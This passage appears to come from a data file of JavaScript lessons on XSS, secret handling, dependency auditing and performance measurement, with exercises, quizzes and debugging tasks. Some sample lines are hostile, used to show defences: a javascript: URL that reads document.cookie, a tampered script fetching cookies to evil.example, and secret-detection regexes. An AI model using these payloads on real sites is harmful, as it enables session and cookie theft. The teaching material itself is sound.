 "prediction": {"code": "const name = \"<i>Sam</i>\";\nconst a = \"Hello \" + name;\nconst b = `Hello ${name}`;\nconsole.log(a === b, a.includes(\"<i>\"));\n", "question": "What is printed?", "options": ["true true", "false true", "true false", "false false"], "answer": 0, "explanation": "Template literals do not escape anything; they are just string concatenation. Escaping only happens if you (or a framework) do it."},
 "debugging": "debug-122",
 "scenario": {"title": "A stored XSS in a support forum", "text": "A forum displayed post titles with innerHTML. An attacker posted a title with an image whose onerror sent visitors' session cookies to another site. The fix: textContent for all user text, HttpOnly cookies, and a Content Security Policy that blocks inline handlers.", "code": "const csp = \"default-src 'self'; script-src 'self'; object-src 'none'\";\nconsole.log(csp.split(\"; \").length + \" directives\");\n"},
 "quiz": [
  Q("q-122-1", "Concept", "Which is safe for inserting untrusted text?", ["innerHTML", "textContent", "insertAdjacentHTML", "document.write"], 1, ["Parses HTML.", "Correct.", "Parses HTML.", "Parses HTML."]),
  Q("q-122-2", "Concept", "Why is a.href = userUrl risky?", ["It is slow", "The URL could be javascript:...", "href is read-only", "It is not risky"], 1, ["No.", "Correct: allow only http(s).", "No.", "It is."]),
  Q("q-122-3", "Concept", "What is stored XSS?", ["XSS in localStorage", "Malicious input saved on the server and shown to other users", "XSS in cookies", "A browser cache bug"], 1, ["No.", "Correct.", "No.", "No."]),
  Q("q-122-4", "Identify the bug", "A team strips <script> tags with a regex but still gets XSS. Why?", ["Regex is slow", "Event-handler attributes like onerror also run script", "Scripts are case-sensitive", "The regex is fine"], 1, ["No.", "Correct: use a real sanitiser or textContent.", "Not the main issue.", "It is not."]),
  Q("q-122-5", "Concept", "What does a Content Security Policy add?", ["Encryption", "A second line of defence that blocks unexpected scripts", "Faster pages", "Input validation"], 1, ["No.", "Correct.", "No.", "No."]),
  Q("q-122-6", "Compare two solutions", "Allow rich text in comments with innerHTML after a custom regex, or with DOMPurify and an allow-list?", ["Custom regex", "DOMPurify with an allow-list", "Either", "Neither"], 1, ["Easily bypassed.", "Correct.", "No.", "Rich text can be done safely."])
 ],
 "summary": ["XSS runs attacker script in your users' browsers.", "Use textContent and createElement for untrusted data.", "Validate URLs: only http(s).", "Sanitise rich HTML with a proven library and add a CSP."],
 "relatedProject": "project-48", "next": "lesson-123",
 "prompts": PR("XSS and safe DOM updates", "Explain XSS using a noticeboard where someone pins a note that is secretly a remote control as the analogy.", "Give me five DOM update snippets and ask which are vulnerable to XSS.", "A user's comment broke the layout of my page and added an image.", "Give me three exercises that convert unsafe DOM code to safe code.", "Review my DOM code for innerHTML with user data, unchecked URLs and missing escaping.")
}
D122 = {"id": "debug-122", "slug": "href-javascript", "lesson": "lesson-122", "level": 5, "category": "Security", "title": "A profile link runs script", "env": "dom",
 "html": '<p id="profile"></p>',
 "problem": "A user set their website to a javascript: URL. Clicking the profile link would run it. Only https links should be created.",
 "reproduce": ["Press **Run Code**.", "Read the href of each link.", "Check how the URL is validated."],
 "expected": "links: 1\nhttps://sam.example/", "actual": "links: 2 (one is javascript:)",
 "broken": """
  function addLink(parent, url) {
    if (url.startsWith("javascript:")) return;
    const a = document.createElement("a");
    a.href = url; a.textContent = url;
    parent.append(a);
  }
  const p = document.querySelector("#profile");
  addLink(p, "https://sam.example/");
  addLink(p, " JAVASCRIPT:alert(document.cookie)");
  console.log("links: " + p.querySelectorAll("a").length);
  for (const a of p.querySelectorAll("a")) if (a.protocol === "https:") console.log(a.href);
 """,
 "fixed": """
  function addLink(parent, url) {
    let parsed;
    try { parsed = new URL(url.trim()); } catch { return; }
    if (parsed.protocol !== "https:") return;
    const a = document.createElement("a");
    a.href = parsed.href; a.textContent = parsed.href;
    parent.append(a);
  }
  const p = document.querySelector("#profile");
  addLink(p, "https://sam.example/");
  addLink(p, " JAVASCRIPT:alert(document.cookie)");
  console.log("links: " + p.querySelectorAll("a").length);
  for (const a of p.querySelectorAll("a")) if (a.protocol === "https:") console.log(a.href);
 """,
 "hints": ["Does startsWith catch upper case and spaces?", "Block-lists miss variations.", "Parse with new URL and allow only the https: protocol."],
 "tests": [{"name": "Only https links", "kind": "output", "expect": ["links: 1", "https://sam.example/"]}],
 "rootCause": "The check looked for the exact lower-case prefix javascript:, but browsers accept any case and leading spaces, so the hostile URL slipped through.",
 "prevention": ["Parse URLs with new URL() and allow-list protocols.", "Never rely on string prefix checks for security.", "Add a Content Security Policy as a second defence."]}

# ------------------------------------------------------------------ Lesson 123
L123 = {
 "number": 123,
 "openingQuestion": "Most breaches do not start with clever code. They start with a leaked key, an over-powered account or an outdated package. How do you close those doors?",
 "objective": "Keep secrets out of code and logs, apply least privilege, assess and update dependencies, read audit results, and use lock files and integrity checks.",
 "prerequisites": ["lesson-122", "lesson-109"], "estimatedMinutes": 50, "skills": ["security", "dependencies"],
 "starter": {"code": "const source = `const stripe = \"sk_live_51Hx...\";\\nconst apiKey = process.env.API_KEY;\\nconst password = \"hunter2\";`;\nconst patterns = [/sk_live_[A-Za-z0-9.]+/, /password\\s*=\\s*\"[^\"]+\"/i];\nsource.split(\"\\n\").forEach((line, i) => { if (patterns.some((p) => p.test(line))) console.log(\"possible secret on line \" + (i + 1)); });\n",
  "note": SEC_NOTE + " All keys shown are fake and truncated."},
 "beginner": [
  "A **secret** is anything that grants access: API keys, passwords, tokens, private keys. Secrets belong in environment variables or a secret manager, never in code or Git.",
  "If a secret is ever committed, treat it as **leaked**: revoke and replace it. Deleting the line does not remove it from Git history, and bots scan public repositories within minutes.",
  "**Least privilege** means every user, key and service gets only the permissions it needs: a read-only key for a dashboard, not an admin key.",
  "Your app includes code written by others (**dependencies**). Run `npm audit` to list known vulnerabilities and keep packages updated."
 ],
 "professional": [
  "Enable secret scanning and push protection on the repository, add a pre-commit scanner (gitleaks or similar), and keep `.env` in `.gitignore`.",
  "Commit `package-lock.json` and install with `npm ci` so every build uses the exact same dependency versions. Review new dependencies: maintenance, download counts, install scripts and how much code they pull in.",
  "Read audit results critically: is the vulnerable function reachable in your use? Is the package only a dev dependency? Fix by updating, replacing or, as a last resort, overriding the version.",
  "Pin third-party scripts loaded from CDNs with Subresource Integrity (`integrity=\"sha384-...\"`), and automate update pull requests (Dependabot, Renovate) so updates arrive small and often."
 ],
 "definitions": [
  {"term": "Secret", "definition": "A credential such as an API key or password that grants access to a system."},
  {"term": "Least privilege", "definition": "Granting only the minimum permissions needed for a task."},
  {"term": "Lock file", "definition": "A file (package-lock.json) recording the exact installed version of every dependency."},
  {"term": "Supply-chain attack", "definition": "An attack through a dependency or build tool rather than your own code."},
  {"term": "Subresource Integrity", "definition": "A hash on a script tag so the browser refuses a file that has been changed."}
 ],
 "visual": {"object": "object-083", "title": "npm dependency graph", "caption": "See how one vulnerable package deep in the tree reaches your app, and which update fixes it."},
 "examples": [
  EX("secret-scan", "Scanning for secrets", "Pattern rules catch common key formats before they are committed.", """
    const rules = [
      { name: "AWS access key", re: /AKIA[0-9A-Z]{16}/ },
      { name: "Private key", re: /-----BEGIN (RSA |EC )?PRIVATE KEY-----/ },
      { name: "Generic API key", re: /(api[_-]?key|secret|token)\\s*[:=]\\s*["'][A-Za-z0-9_\\-]{16,}["']/i },
      { name: "Password literal", re: /password\\s*[:=]\\s*["'][^"']+["']/i }
    ];
    const files = {
      "src/config.js": "export const apiKey = process.env.API_KEY;\\nconst secret = 'demo_abcdefghijklmnop1234';",
      "scripts/deploy.sh": "export AWS_KEY=AKIAABCDEFGHIJKLMNOP",
      "README.md": "Set password: '<your password>' in .env"
    };
    for (const [file, text] of Object.entries(files)) text.split("\\n").forEach((line, i) => {
      for (const r of rules) if (r.re.test(line)) console.log(file + ":" + (i + 1), r.name);
    });
   """, ["src/config.js:2 Generic API key", "scripts/deploy.sh:1 AWS access key", "README.md:1 Password literal"], ["Thinking a private repository makes committed secrets safe."], "Add an allow-list so the README placeholder is not reported.", ["secret scanning", "regular expressions"], "security", "repository hygiene"),
  EX("least-privilege", "Least privilege for API keys", "Give each key only the scopes its job needs, and check scopes on every request.", """
    const keys = {
      "key-dashboard": { scopes: ["orders:read"] },
      "key-warehouse": { scopes: ["orders:read", "orders:ship"] },
      "key-admin": { scopes: ["*"] }
    };
    function allowed(key, scope) {
      const k = keys[key];
      if (!k) return 401;
      return k.scopes.includes("*") || k.scopes.includes(scope) ? 200 : 403;
    }
    for (const [key, scope] of [["key-dashboard", "orders:read"], ["key-dashboard", "orders:refund"], ["key-warehouse", "orders:ship"], ["key-unknown", "orders:read"]]) console.log(key.padEnd(14), scope.padEnd(14), allowed(key, scope));
   """, ["key-dashboard  orders:read    200", "key-dashboard  orders:refund  403", "key-warehouse  orders:ship    200", "key-unknown    orders:read    401"], ["Using one admin key for every integration, so any leak exposes everything."], "Add expiry dates to keys and reject expired ones.", ["least privilege", "scopes"], "security", "API keys", difficulty="intermediate"),
  EX("audit", "Reading an audit report", "Group findings by severity and decide what to fix first: production dependencies with high severity.", """
    const audit = [
      { name: "minimist", severity: "critical", via: "mkdirp > minimist", dev: true, fixAvailable: true },
      { name: "semver", severity: "moderate", via: "semver", dev: false, fixAvailable: true },
      { name: "express", severity: "high", via: "express", dev: false, fixAvailable: true },
      { name: "ansi-regex", severity: "low", via: "chalk > ansi-regex", dev: true, fixAvailable: false }
    ];
    const rank = { critical: 4, high: 3, moderate: 2, low: 1 };
    const sorted = [...audit].sort((a, b) => Number(a.dev) - Number(b.dev) || rank[b.severity] - rank[a.severity]);
    for (const f of sorted) console.log((f.dev ? "dev " : "prod") + "  " + f.severity.padEnd(8) + " " + f.name.padEnd(10) + " via " + f.via + (f.fixAvailable ? "" : "  (no fix yet)"));
   """, ["prod  high     express    via express", "prod  moderate semver     via semver", "dev   critical minimist   via mkdirp > minimist", "dev   low      ansi-regex via chalk > ansi-regex  (no fix yet)"], ["Running npm audit fix --force blindly, which can install breaking major versions."], "Count findings per severity.", ["npm audit", "triage"], "security", "dependencies", difficulty="intermediate"),
  EX("integrity", "Subresource Integrity", "The browser hashes a downloaded script and refuses it if the hash differs from the one in the page.", """
    async function sri(text) {
      const hash = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(text));
      return "sha256-" + btoa(String.fromCharCode(...new Uint8Array(hash)));
    }
    (async () => {
      const original = "export const add = (a, b) => a + b;";
      const pinned = await sri(original);
      console.log("pinned:", pinned.slice(0, 20) + "…");
      const served = original.replace("a + b", "(fetch('https://evil.example?c=' + document.cookie), a + b)");
      console.log("original accepted:", (await sri(original)) === pinned);
      console.log("tampered accepted:", (await sri(served)) === pinned);
    })();
   """, ["pinned: sha256-UEBUTwkiTIumf…", "original accepted: true", "tampered accepted: false"], ["Loading scripts from a CDN without integrity, so a compromised CDN serves malicious code to every visitor."], "Generate the integrity attribute for a <script> tag string.", ["Subresource Integrity", "hashing", "supply chain"], "security", "CDN scripts", difficulty="advanced")
 ],
 "exercises": [
  {"type": "A", "slug": "mask-log", "title": "Keep secrets out of logs", "objective": "Redact secrets before logging a request.",
   "starter": """
    function logRequest(req) {
      console.log(JSON.stringify({ method: req.method, url: req.url, headers: req.headers }));
    }
    logRequest({ method: "GET", url: "/orders", headers: { authorization: "Bearer demo-token-1234567890", accept: "application/json", cookie: "sid=abc123" } });
   """,
   "prediction": {"question": "What ends up in the log?", "options": ["Only the URL", "The full bearer token and session cookie", "Nothing", "Hashed values"], "answer": 1, "explanation": "All headers are logged as they are, including credentials."},
   "instructions": ["Predict, then run.", "Replace the values of authorization and cookie headers with `[redacted]`.", "Press **Run Tests**."],
   "sampleInput": "a request with credentials", "expectedOutput": "{\"method\":\"GET\",\"url\":\"/orders\",\"headers\":{\"authorization\":\"[redacted]\",\"accept\":\"application/json\",\"cookie\":\"[redacted]\"}}",
   "hints": ["Which headers carry credentials?", "Build a new headers object; do not change the original.", "Object.fromEntries(Object.entries(h).map(([k, v]) => [k, SENSITIVE.includes(k) ? \"[redacted]\" : v]))"],
   "solution": """
    const SENSITIVE = ["authorization", "cookie", "set-cookie", "x-api-key"];
    function logRequest(req) {
      const headers = Object.fromEntries(Object.entries(req.headers).map(([k, v]) => [k, SENSITIVE.includes(k.toLowerCase()) ? "[redacted]" : v]));
      console.log(JSON.stringify({ method: req.method, url: req.url, headers }));
    }
    logRequest({ method: "GET", url: "/orders", headers: { authorization: "Bearer demo-token-1234567890", accept: "application/json", cookie: "sid=abc123" } });
   """,
   "tests": [{"name": "Credentials redacted", "kind": "output", "expect": ["{\"method\":\"GET\",\"url\":\"/orders\",\"headers\":{\"authorization\":\"[redacted]\",\"accept\":\"application/json\",\"cookie\":\"[redacted]\"}}"]}]},
  {"type": "B", "slug": "semver-check", "title": "Is the installed version vulnerable?", "objective": "Compare semantic versions against an advisory's vulnerable range.",
   "starter": """
    // compare(a, b) compares "MAJOR.MINOR.PATCH" strings numerically: negative, 0 or positive.
    // isVulnerable(installed, advisory) where advisory = { introduced: "x.y.z", fixed: "x.y.z" }
    //   is true when introduced <= installed < fixed.
    const advisory = { introduced: "4.0.0", fixed: "4.17.21" };
    for (const v of ["3.10.1", "4.0.0", "4.17.20", "4.17.21", "4.18.0"]) console.log(v, isVulnerable(v, advisory));
   """,
   "instructions": ["Write `compare` and `isVulnerable`.", "Compare numbers, not strings (\"4.10.0\" > \"4.9.0\").", "Press **Run Tests**."],
   "sampleInput": "five versions", "expectedOutput": "3.10.1 false\n4.0.0 true\n4.17.20 true\n4.17.21 false\n4.18.0 false",
   "hints": ["Split on \".\" and map to Number.", "Loop over the three parts and return the first non-zero difference.", "compare(installed, introduced) >= 0 && compare(installed, fixed) < 0"],
   "solution": """
    function compare(a, b) {
      const x = a.split(".").map(Number), y = b.split(".").map(Number);
      for (let i = 0; i < 3; i++) if (x[i] !== y[i]) return x[i] - y[i];
      return 0;
    }
    const isVulnerable = (installed, { introduced, fixed }) => compare(installed, introduced) >= 0 && compare(installed, fixed) < 0;
    const advisory = { introduced: "4.0.0", fixed: "4.17.21" };
    for (const v of ["3.10.1", "4.0.0", "4.17.20", "4.17.21", "4.18.0"]) console.log(v, isVulnerable(v, advisory));
   """,
   "tests": [{"name": "Checks the range", "kind": "output", "expect": ["3.10.1 false", "4.0.0 true", "4.17.20 true", "4.17.21 false", "4.18.0 false"]},
             {"name": "Numeric comparison", "kind": "value", "expr": "compare(\"4.10.0\", \"4.9.9\") > 0", "expect": True}]},
  {"type": "C", "slug": "dependency-policy", "title": "A dependency policy check", "objective": "Check a package.json and lock data against a team's dependency policy.",
   "starter": """
    // checkPolicy(pkg, lock) returns a list of problems (strings) in this order:
    //   1. for each dependency in pkg.dependencies whose range starts with "*" or is "latest": "<name>: unpinned range <range>"
    //   2. for each package in lock (an object name -> { version, license, hasInstallScript }):
    //        license not in ["MIT", "ISC", "Apache-2.0", "BSD-3-Clause"]  -> "<name>: license <license> needs review"
    //        hasInstallScript true                                       -> "<name>: runs an install script"
    //   3. if pkg.scripts has no "audit" script: "missing audit script"
    const pkg = { dependencies: { express: "^4.21.0", leftpad: "*", chalk: "latest" }, scripts: { test: "node --test" } };
    const lock = { express: { version: "4.21.1", license: "MIT" }, leftpad: { version: "1.0.0", license: "WTFPL" }, sharp: { version: "0.33.0", license: "Apache-2.0", hasInstallScript: true } };
    for (const p of checkPolicy(pkg, lock)) console.log(p);
   """,
   "instructions": ["Write `checkPolicy(pkg, lock)`.", "Keep the order of the rules.", "Press **Run Tests**."],
   "sampleInput": "package.json and lock data", "expectedOutput": "leftpad: unpinned range *\nchalk: unpinned range latest\nleftpad: license WTFPL needs review\nsharp: runs an install script\nmissing audit script",
   "hints": ["Object.entries(pkg.dependencies || {})", "const OK = [\"MIT\", \"ISC\", \"Apache-2.0\", \"BSD-3-Clause\"];", "if (!(pkg.scripts && pkg.scripts.audit)) problems.push(\"missing audit script\");"],
   "solution": """
    function checkPolicy(pkg, lock) {
      const problems = [];
      for (const [name, range] of Object.entries(pkg.dependencies || {})) if (range.startsWith("*") || range === "latest") problems.push(name + ": unpinned range " + range);
      const OK = ["MIT", "ISC", "Apache-2.0", "BSD-3-Clause"];
      for (const [name, info] of Object.entries(lock)) {
        if (!OK.includes(info.license)) problems.push(name + ": license " + info.license + " needs review");
        if (info.hasInstallScript) problems.push(name + ": runs an install script");
      }
      if (!(pkg.scripts && pkg.scripts.audit)) problems.push("missing audit script");
      return problems;
    }
    const pkg = { dependencies: { express: "^4.21.0", leftpad: "*", chalk: "latest" }, scripts: { test: "node --test" } };
    const lock = { express: { version: "4.21.1", license: "MIT" }, leftpad: { version: "1.0.0", license: "WTFPL" }, sharp: { version: "0.33.0", license: "Apache-2.0", hasInstallScript: true } };
    for (const p of checkPolicy(pkg, lock)) console.log(p);
   """,
   "tests": [{"name": "Reports problems", "kind": "output", "expect": ["leftpad: unpinned range *", "chalk: unpinned range latest", "leftpad: license WTFPL needs review", "sharp: runs an install script", "missing audit script"]},
             {"name": "Clean project", "kind": "value", "expr": "checkPolicy({ dependencies: { a: \"1.2.3\" }, scripts: { audit: \"npm audit\" } }, { a: { license: \"MIT\" } }).length", "expect": 0}]}
 ],
 "prediction": {"code": "const committed = [\"add api\", \"oops: remove key\", \"fix typo\"];\nconst keyStillInHistory = committed.indexOf(\"add api\") < committed.indexOf(\"oops: remove key\");\nconsole.log(keyStillInHistory ? \"rotate the key\" : \"safe\");\n", "question": "A key was committed, then removed in a later commit. What should you do?", "options": ["Nothing: it is deleted", "Rotate (revoke and replace) the key", "Make the repo private", "Force-push only"], "answer": 1, "explanation": "The key is still in history and may already have been copied. Revoke it."},
 "debugging": "debug-123",
 "scenario": {"title": "A leaked key caught in minutes", "text": "A developer accidentally pushed a cloud API key in a config file. Push protection blocked the push and named the line. They moved the key to the deployment's secret store, revoked the old key anyway, and added the file pattern to the secret scanner.", "code": "console.log([\"block push\", \"move to secret store\", \"revoke old key\", \"add scanner rule\"].join(\" → \"));\n"},
 "quiz": [
  Q("q-123-1", "Concept", "Where should an API key live?", ["In the source code", "In an environment variable or secret manager", "In the README", "In a comment"], 1, ["Never.", "Correct.", "Never.", "Never."]),
  Q("q-123-2", "Concept", "What is least privilege?", ["Giving everyone admin", "Granting only the permissions a task needs", "Using fewer packages", "Hiding errors"], 1, ["Opposite.", "Correct.", "No.", "No."]),
  Q("q-123-3", "Concept", "Why commit package-lock.json?", ["It is required by Git", "So every install gets the exact same versions", "It speeds up the editor", "It stores secrets"], 1, ["No.", "Correct.", "No.", "Never."]),
  Q("q-123-4", "Identify the bug", "A team deleted a committed password in the next commit. Why are they still exposed?", ["They are not", "The password remains in Git history", "Git encrypts history", "The file is cached"], 1, ["They are.", "Correct: rotate it.", "No.", "Not the main reason."]),
  Q("q-123-5", "Concept", "What does Subresource Integrity protect against?", ["Slow CDNs", "A CDN serving a modified script", "XSS in your own code", "Expired certificates"], 1, ["No.", "Correct.", "No.", "No."]),
  Q("q-123-6", "Compare two solutions", "npm audit fix --force on every warning, or triage by severity, reachability and dependency type?", ["--force always", "Triage first", "Ignore audits", "Delete node_modules"], 1, ["Can break the app with major updates.", "Correct.", "No.", "No."])
 ],
 "summary": ["Secrets live outside code; leaked ones must be rotated.", "Apply least privilege to users, keys and services.", "Lock, audit and update dependencies thoughtfully.", "Pin third-party scripts with integrity hashes."],
 "relatedProject": "project-48", "next": "lesson-124",
 "prompts": PR("secrets, permissions and dependency security", "Explain secrets and least privilege using office key cards with different access levels as the analogy.", "Give me five code snippets and ask which ones leak secrets.", "npm audit reports 30 vulnerabilities and I do not know where to start.", "Give me three exercises on secret scanning, permission scopes and dependency checks.", "Review my repository setup for committed secrets, over-powered keys and unpinned dependencies.")
}
D123 = {"id": "debug-123", "slug": "scope-wildcard", "lesson": "lesson-123", "level": 5, "category": "Security", "title": "A read-only key can delete orders", "env": "worker",
 "problem": "The dashboard's key has the scope orders:read, but it was allowed to call orders:delete.",
 "reproduce": ["Press **Run Code**.", "Check the decision for each scope.", "Look at how scopes are matched."],
 "expected": "orders:read -> allowed\norders:delete -> denied", "actual": "orders:read -> allowed\norders:delete -> allowed",
 "broken": """
  const key = { scopes: ["orders:read"] };
  function allowed(key, needed) {
    return key.scopes.some((s) => needed.startsWith(s.split(":")[0]));
  }
  for (const s of ["orders:read", "orders:delete"]) console.log(s + " -> " + (allowed(key, s) ? "allowed" : "denied"));
 """,
 "fixed": """
  const key = { scopes: ["orders:read"] };
  function allowed(key, needed) {
    return key.scopes.some((s) => s === needed || s === "*");
  }
  for (const s of ["orders:read", "orders:delete"]) console.log(s + " -> " + (allowed(key, s) ? "allowed" : "denied"));
 """,
 "hints": ["What does s.split(\":\")[0] give for orders:read?", "Only the resource name is compared, not the action.", "Compare whole scopes exactly."],
 "tests": [{"name": "Exact scope matching", "kind": "output", "expect": ["orders:read -> allowed", "orders:delete -> denied"]}],
 "rootCause": "The check compared only the resource part of the scope (orders), so any action on orders was allowed for a read-only key.",
 "prevention": ["Match permissions exactly and deny by default.", "Test that each key is refused for actions outside its scopes.", "Keep scope lists small and explicit."]}

# ------------------------------------------------------------------ Lesson 124
L124 = {
 "number": 124,
 "openingQuestion": "\"The app feels slow\" is not something you can fix. How do you turn it into numbers that show exactly what is slow and whether your change helped?",
 "objective": "Measure performance reliably: performance.now, marks and measures, repeated runs with median and percentiles, Core Web Vitals, and budgets that catch regressions.",
 "prerequisites": ["lesson-123", "lesson-102"], "estimatedMinutes": 50, "skills": ["performance", "measurement"],
 "starter": {"code": "const t0 = performance.now();\nlet total = 0;\nfor (let i = 0; i < 200000; i++) total += i % 7;\nconst ms = performance.now() - t0;\nconsole.log(\"total:\", total);\nconsole.log(\"took under a second?\", ms < 1000);\n",
  "note": "Timings depend on the device and on what else it is doing, so examples print comparisons and counts rather than exact milliseconds."},
 "beginner": [
  "**Measure before you optimise.** Guesses about what is slow are usually wrong; numbers show where time actually goes.",
  "`performance.now()` returns a precise timestamp in milliseconds. Subtract a start time from an end time to measure a piece of work.",
  "One measurement is noisy. Run the work several times and look at the **median** (the middle value), not only the average, which a single slow run can distort.",
  "For web pages, Google's **Core Web Vitals** describe what users feel: **LCP** (how fast the main content appears), **INP** (how quickly the page responds to input) and **CLS** (how much the layout jumps)."
 ],
 "professional": [
  "Use `performance.mark()` and `performance.measure()` to name spans of work; they appear in the DevTools Performance panel and can be collected with PerformanceObserver.",
  "Report percentiles: p75 is the standard for Web Vitals, p95/p99 for server latency. Averages hide the slow experiences that users complain about.",
  "Measure real users (RUM) as well as lab tests (Lighthouse): lab tests are repeatable, field data shows real devices and networks.",
  "Set **performance budgets** (bundle size, LCP, API p95) and check them in CI so regressions fail the build instead of being discovered by users."
 ],
 "definitions": [
  {"term": "performance.now()", "definition": "A high-resolution timestamp in milliseconds for measuring durations."},
  {"term": "Median", "definition": "The middle value of sorted measurements, less affected by outliers than the mean."},
  {"term": "Percentile (p95)", "definition": "The value below which 95% of measurements fall."},
  {"term": "Core Web Vitals", "definition": "Google's user-experience metrics: LCP, INP and CLS."},
  {"term": "Performance budget", "definition": "A limit on a metric (size, time) that a project agrees not to exceed."}
 ],
 "visual": {"object": "object-096", "title": "Performance measurement lab", "caption": "Run a task many times and see the spread of timings, the median and the percentiles."},
 "examples": [
  EX("stats", "Median and percentiles", "Summarise repeated timings with the median and p95 instead of a single number.", """
    const timings = [12, 11, 13, 12, 95, 12, 14, 11, 13, 12, 12, 40, 13, 12, 11, 12, 13, 12, 14, 12];
    const sorted = [...timings].sort((a, b) => a - b);
    const pct = (p) => sorted[Math.min(sorted.length - 1, Math.ceil((p / 100) * sorted.length) - 1)];
    const mean = timings.reduce((s, x) => s + x, 0) / timings.length;
    console.log("mean:", mean.toFixed(1), "ms");
    console.log("median:", pct(50), "ms | p75:", pct(75), "ms | p95:", pct(95), "ms | max:", sorted.at(-1), "ms");
   """, ["mean: 17.8 ms", "median: 12 ms | p75: 13 ms | p95: 40 ms | max: 95 ms"], ["Reporting the mean only, which two slow runs pushed up by 45%."], "Compute p99 and explain why it equals the max here.", ["median", "percentiles"], "performance", "monitoring"),
  EX("benchmark", "A fair micro-benchmark", "Warm up, repeat, take the median and compare two approaches on the same data.", """
    function bench(fn, runs = 15) {
      for (let i = 0; i < 3; i++) fn();                       // warm-up
      const times = [];
      for (let i = 0; i < runs; i++) { const t = performance.now(); fn(); times.push(performance.now() - t); }
      return times.sort((a, b) => a - b)[Math.floor(runs / 2)];
    }
    const ids = Array.from({ length: 3000 }, (_, i) => "id" + i);
    const lookups = Array.from({ length: 3000 }, (_, i) => "id" + ((i * 7) % 3000));
    const set = new Set(ids);
    const withArray = () => lookups.filter((x) => ids.includes(x)).length;
    const withSet = () => lookups.filter((x) => set.has(x)).length;
    console.log("same answer:", withArray() === withSet(), withSet());
    console.log("Set faster than Array.includes:", bench(withSet) < bench(withArray));
   """, ["same answer: true 3000", "Set faster than Array.includes: true"], ["Timing a single run without warm-up, which mostly measures the engine compiling the code."], "Increase the list to 10,000 and see how the gap grows.", ["benchmarking", "Set vs Array"], "performance", "data processing", difficulty="intermediate"),
  EX("marks", "Marks and measures", "Name the phases of a task; the measures appear in DevTools' Performance panel.", """
    performance.clearMarks(); performance.clearMeasures();   // start from a clean timeline
    performance.mark("load-start");
    const rows = Array.from({ length: 5000 }, (_, i) => ({ id: i, price: (i * 37) % 100 }));
    performance.mark("load-end");
    const expensive = rows.filter((r) => r.price > 90).map((r) => r.id);
    performance.mark("filter-end");
    performance.measure("load", "load-start", "load-end");
    performance.measure("filter", "load-end", "filter-end");
    for (const m of performance.getEntriesByType("measure")) console.log(m.name, "measured:", m.duration >= 0);
    console.log("expensive rows:", expensive.length);
   """, ["load measured: true", "filter measured: true", "expensive rows: 450"], ["Leaving thousands of marks in production code without clearing them (performance.clearMarks)."], "Use a PerformanceObserver to log each measure as it is recorded.", ["performance.mark", "User Timing"], "performance", "dashboard", difficulty="intermediate"),
  EX("budgets", "Checking a performance budget", "Compare measured values to agreed budgets and fail the check when one is exceeded.", """
    const budgets = { "bundle.js (KB)": 170, "LCP p75 (ms)": 2500, "INP p75 (ms)": 200, "CLS p75": 0.1, "API p95 (ms)": 300 };
    const measured = { "bundle.js (KB)": 182.4, "LCP p75 (ms)": 2140, "INP p75 (ms)": 240, "CLS p75": 0.04, "API p95 (ms)": 280 };
    let failures = 0;
    for (const [metric, limit] of Object.entries(budgets)) {
      const value = measured[metric], over = value > limit;
      if (over) failures++;
      console.log((over ? "✗ " : "✓ ") + metric.padEnd(15) + String(value).padStart(7) + " / " + limit);
    }
    console.log(failures ? failures + " budget(s) exceeded: fail the build" : "all budgets met");
   """, ["✗ bundle.js (KB)   182.4 / 170", "✓ LCP p75 (ms)      2140 / 2500", "✗ INP p75 (ms)       240 / 200", "✓ CLS p75           0.04 / 0.1", "✓ API p95 (ms)       280 / 300", "2 budget(s) exceeded: fail the build"], ["Measuring once at launch and never again, so the site slowly gets heavier."], "Add a 10% warning zone before a budget fails.", ["budgets", "Web Vitals"], "performance", "CI", difficulty="advanced")
 ],
 "exercises": [
  {"type": "A", "slug": "median-not-mean", "title": "Median, not mean", "objective": "Report the median so one slow outlier does not distort the result.",
   "starter": """
    const times = [20, 21, 19, 22, 20, 300, 21];
    const result = times.reduce((s, t) => s + t, 0) / times.length;
    console.log("typical time:", result, "ms");
   """,
   "prediction": {"question": "What is printed?", "options": ["typical time: 20 ms", "typical time: 60.43 ms (roughly)", "typical time: 21 ms", "typical time: 300 ms"], "answer": 1, "explanation": "The 300 ms outlier pulls the mean far above what most runs took."},
   "instructions": ["Predict, then run.", "Sort a copy of the times numerically and take the middle value.", "Press **Run Tests**."],
   "sampleInput": "seven timings", "expectedOutput": "typical time: 21 ms",
   "hints": ["What does one slow run do to the average?", "Sort with (a, b) => a - b.", "sorted[Math.floor(sorted.length / 2)]"],
   "solution": """
    const times = [20, 21, 19, 22, 20, 300, 21];
    const sorted = [...times].sort((a, b) => a - b);
    const result = sorted[Math.floor(sorted.length / 2)];
    console.log("typical time:", result, "ms");
   """,
   "tests": [{"name": "Median reported", "kind": "output", "expect": ["typical time: 21 ms"]}]},
  {"type": "B", "slug": "percentile", "title": "A percentile function", "objective": "Compute percentiles using the nearest-rank method.",
   "starter": """
    // percentile(values, p) uses the nearest-rank method:
    //   sort ascending; rank = Math.ceil(p / 100 * n); return sorted[rank - 1] (rank at least 1)
    //   an empty array returns null; do not change the input array
    const latencies = [120, 85, 95, 300, 110, 90, 105, 100, 98, 1500];
    console.log(percentile(latencies, 50), percentile(latencies, 90), percentile(latencies, 99), percentile([], 50));
   """,
   "instructions": ["Write `percentile(values, p)`.", "Press **Run Tests**."],
   "sampleInput": "ten latencies", "expectedOutput": "100 300 1500 null",
   "hints": ["const sorted = [...values].sort((a, b) => a - b);", "Math.max(1, Math.ceil(p / 100 * sorted.length))", "if (!values.length) return null;"],
   "solution": """
    function percentile(values, p) {
      if (!values.length) return null;
      const sorted = [...values].sort((a, b) => a - b);
      const rank = Math.max(1, Math.ceil((p / 100) * sorted.length));
      return sorted[rank - 1];
    }
    const latencies = [120, 85, 95, 300, 110, 90, 105, 100, 98, 1500];
    console.log(percentile(latencies, 50), percentile(latencies, 90), percentile(latencies, 99), percentile([], 50));
   """,
   "tests": [{"name": "Percentiles", "kind": "output", "expect": ["100 300 1500 null"]},
             {"name": "Input not mutated", "kind": "value", "expr": "(() => { const a = [3, 1, 2]; percentile(a, 50); return a.join(); })()", "expect": "3,1,2"},
             {"name": "p0 gives the minimum", "kind": "value", "expr": "percentile([5, 9, 1], 0)", "expect": 1}]},
  {"type": "C", "slug": "timing-wrapper", "title": "Instrument a function", "objective": "Wrap any function so its calls are timed and summarised.",
   "starter": """
    // timed(name, fn, clock) returns a wrapper with the same behaviour as fn (sync or async) that records
    // the duration of every call using clock() (milliseconds). timed.report() is NOT needed; instead:
